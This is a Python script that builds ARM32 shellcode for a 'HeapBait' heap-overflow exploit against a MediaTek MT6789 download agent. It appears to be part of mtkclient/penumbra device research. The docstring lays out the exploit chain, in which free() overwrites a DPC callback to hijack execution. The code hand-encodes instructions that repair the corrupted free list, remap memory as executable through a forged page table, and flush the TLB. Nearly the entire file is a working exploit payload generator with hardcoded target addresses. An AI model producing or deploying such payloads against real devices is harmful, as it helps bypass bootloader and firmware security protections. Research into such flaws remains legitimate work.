#!/usr/bin/env python3
"""HeapBait payload for taiko (MT6789, ARM32 DA2) — shellcode for penumbra's
HeapBait (AIO1 sled + AIO2 overflow → free() writes dpc->cb → DPC call).

What the shellcode does (runs at <sled addr> + slide, called as dpc->cb(arg)
from 0x4000a804, lr = 0x4000a808):
  1. unlink free-list nodes outside the heap range (the fake chunk that
     free() inserted at 0x400673e4 while setting dpc->cb);
  2. build a 512 x 8 B L2 page table (4 KB aligned) in its own payload
     area: 2 MB block descriptors — blocks 0 and 1 (0x000000-0x3FFFFF, the
     DA1 image starts at 0x1FFF44) Normal NC (AttrIndx 1) + XN=0; all other
     blocks as before (Device, XN);
  3. L1[0] (0x400673c0) = table descriptor (base | 3, high 0);
  4. TLBIALL + DSB + ISB; return via pop {r4-r11, pc}.

Run: mtkclient/.venv/bin/python brom_da_test/build_hb_payload.py
"""
import struct
import sys

from capstone import Cs, CS_ARCH_ARM, CS_MODE_ARM

MD = Cs(CS_ARCH_ARM, CS_MODE_ARM)
BASE = 0          # the code is position independent: addresses are offsets

NOP = 0xE320F000
SHELL = 0x400674E0     # free-list head (theheap 0x400674d8 + 8)
HBASE = 0x40075400
HEND = 0x72075400      # 0x40075400 + 0x32000000
L1 = 0x400673C0


def movw(rd, imm16):
    return 0xE3000000 | (((imm16 >> 12) & 0xF) << 16) | (rd << 12) | (imm16 & 0xFFF)


def movt(rd, imm16):
    return 0xE3400000 | (((imm16 >> 12) & 0xF) << 16) | (rd << 12) | (imm16 & 0xFFF)


def arm_imm(v):
    """Return (imm8, rot) for ROR(imm8, 2*rot) == v, or None."""
    for rot in range(16):
        for b in range(256):
            x = b if rot == 0 else ((b >> (2 * rot)) | (b << (32 - 2 * rot))) & 0xFFFFFFFF
            if x == v:
                return b, rot
    return None


def mov_imm(rd, v):
    e = arm_imm(v)
    assert e, hex(v)
    b, rot = e
    return 0xE3A00000 | (rd << 12) | (rot << 8) | b


def cmp_imm(rn, v):
    e = arm_imm(v)
    assert e, hex(v)
    b, rot = e
    return 0xE3500000 | (rn << 16) | (rot << 8) | b


def add_imm(rd, rn, v):
    e = arm_imm(v)
    assert e, hex(v)
    b, rot = e
    return 0xE2800000 | (rn << 16) | (rd << 12) | (rot << 8) | b


def ldr_imm(rd, rn, imm=0):
    return 0xE5900000 | (rn << 16) | (rd << 12) | imm


def str_imm(rt, rn, imm=0):
    return 0xE5800000 | (rn << 16) | (rt << 12) | imm


def stm(rt_, rn, reglist, wb=False):
    # STMIA rn{!}, {list}
    return 0xE8800000 | ((1 if wb else 0) << 21) | (rn << 16) | reglist


def b(cond, target_off, this_off):
    imm = (target_off - (this_off + 8)) >> 2
    return (cond << 28) | 0x0A000000 | (imm & 0xFFFFFF)


def build(sled_addr):
    code = []
    labels = {}

    def emit(w):
        code.append(w)

    def here():
        return len(code) * 4

    # --- 1. free-list repair: unlink nodes outside [HBASE, HEND) ---
    emit(0xE92D4FF0)                        # push {r4-r11, lr}
    emit(movw(1, SHELL & 0xFFFF))           # r1 = head
    emit(movt(1, SHELL >> 16))
    emit(movw(2, HBASE & 0xFFFF))            # r2 = heap base
    emit(movt(2, HBASE >> 16))
    emit(movw(3, HEND & 0xFFFF))             # r3 = heap end
    emit(movt(3, HEND >> 16))
    labels["loop1"] = here()
    emit(ldr_imm(12, 1, 4))                  # r12 = node = r1->next
    emit(0xE15C0001)                         # cmp r12, r1
    fix_eq = len(code); emit(0)              # beq done1
    emit(0xE15C0002)                         # cmp r12, r2
    fix_lo = len(code); emit(0)              # blo unlink1
    emit(0xE15C0003)                         # cmp r12, r3
    fix_hs = len(code); emit(0)              # bhs unlink1
    emit(0xE1A0100C)                         # mov r1, r12
    emit(0)                                  # b loop1 (placeholder)
    fix_b1 = len(code) - 1
    labels["unlink1"] = here()
    emit(0xE59C0000)                         # ldr r0, [r12]
    emit(ldr_imm(4, 12, 4))                  # r4 = next
    emit(str_imm(4, 0, 4))                   # prev->next = next
    emit(str_imm(0, 4, 0))                   # next->prev = prev
    emit(0)                                  # b loop1 (placeholder)
    fix_b2 = len(code) - 1
    labels["done1"] = here()

    # --- 2. build the L2 table at a 4 KB aligned address in our area ---
    emit(0xE1A0500F)                         # mov r5, pc
    pc_after_mov = here() + 8                 # mov is the previous insn
    fix_adr = len(code); emit(0)             # add r5, r5, #imm (placeholder)
    emit(0xE1A05625)                          # lsr r5, r5, #12
    emit(add_imm(5, 5, 1))                    # add r5, r5, #1
    emit(0xE1A05605)                          # lsl r5, r5, #12
    emit(mov_imm(6, 0))                       # r6 = i = 0
    emit(0xE1A07005)                         # mov r7, r5
    emit(movw(4, 0x0401))                     # r4 = 0x401 (AttrIndx 0, AF, valid)
    emit(mov_imm(8, 0x400000))                # r8 = 0x400000 (XN)
    labels["fill"] = here()
    emit(0xE1840A86)                         # orr r0, r4, r6, lsl #21
    emit(stm(0, 7, 0x101, wb=True))          # stmia r7!, {r0, r8}
    emit(add_imm(6, 6, 1))                    # add r6, r6, #1
    emit(cmp_imm(6, 512))                     # cmp r6, #512
    fix_ne = len(code); emit(0)              # bne fill
    # blocks 0 and 1: Normal NC + XN=0
    emit(movw(0, 0x0405))                     # movw r0, #0x0405
    emit(mov_imm(1, 0))                       # r1 = 0
    emit(stm(0, 5, 0x3))                     # stmia r5, {r0, r1}
    emit(movw(0, 0x0405))                     # movw r0, #0x0405
    emit(movt(0, 0x0020))                     # movt r0, #0x0020 -> 0x200405
    emit(add_imm(2, 5, 8))                    # add r2, r5, #8
    emit(stm(0, 2, 0x3))                     # stmia r2, {r0, r1}

    # --- 3. L1[0] = table descriptor ---
    emit(0xE3850003)                         # orr r0, r5, #3
    emit(mov_imm(1, 0))                       # r1 = 0
    emit(movw(2, L1 & 0xFFFF))                # movw r2, #0x73c0
    emit(movt(2, L1 >> 16))                   # movt r2, #0x4006
    emit(stm(0, 2, 0x3))                     # stmia r2, {r0, r1}

    # --- 4. TLBIALL + barriers, return ---
    emit(mov_imm(0, 0))                       # r0 = 0
    emit(0xEE080F17)                         # mcr p15,0,r0,c8,c7,0 (TLBIALL)
    emit(0xF57FF04F)                         # dsb sy
    emit(0xF57FF06F)                         # isb
    emit(0xE8BD8FF0)                         # pop {r4-r11, pc}

    # --- patch the local branches ---
    def setb(idx, cond, target_label):
        code[idx] = b(cond, labels[target_label], idx * 4)

    setb(fix_eq, 0, "done1")                 # beq
    setb(fix_lo, 3, "unlink1")               # blo
    setb(fix_hs, 2, "unlink1")               # bhs
    setb(fix_b1, 0xE, "loop1")               # b (always)
    setb(fix_b2, 0xE, "loop1")
    setb(fix_ne, 1, "fill")                  # bne

    # --- area: choose area_off so imm = area_off - (pc_after_mov) is encodable ---
    end_off = here()
    gap = None
    for cand in (0x1000, 0x800, 0x2000, 0x200):
        area_off = pc_after_mov + cand
        if area_off >= end_off and arm_imm(cand):
            gap = cand
            break
    assert gap, hex(end_off)
    area_off = pc_after_mov + gap
    pad = area_off - end_off
    assert pad % 4 == 0
    code += [NOP] * (pad // 4)
    imm8, rot = arm_imm(gap)
    code[fix_adr] = 0xE2855000 | (rot << 8) | imm8   # add r5, r5, #gap

    blob = b"".join(struct.pack("<I", w) for w in code)
    blob += b"\x00" * 0x2000                  # table area (aligned at run time)
    return blob, area_off


def main():
    out = "brom_da_test/hb_payload.bin"
    sled_addr = int(sys.argv[1], 0) if len(sys.argv) > 1 else 0x44875400
    blob, area_off = build(sled_addr)
    open(out, "wb").write(blob)
    print(f"payload {len(blob)} B, code {area_off} B, table area at 0x{area_off:x}, "
          f"sled addr 0x{sled_addr:x}")
    for i in range(0, min(len(blob), area_off), 4):
        w = struct.unpack_from("<I", blob, i)[0]
        ins = list(MD.disasm(struct.pack("<I", w), i))
        print(f"  {i:04x} {w:08x}  {ins[0].mnemonic} {ins[0].op_str}" if ins else f"  {i:04x} {w:08x}")
    print("wrote", out, len(blob))


if __name__ == "__main__":
    main()
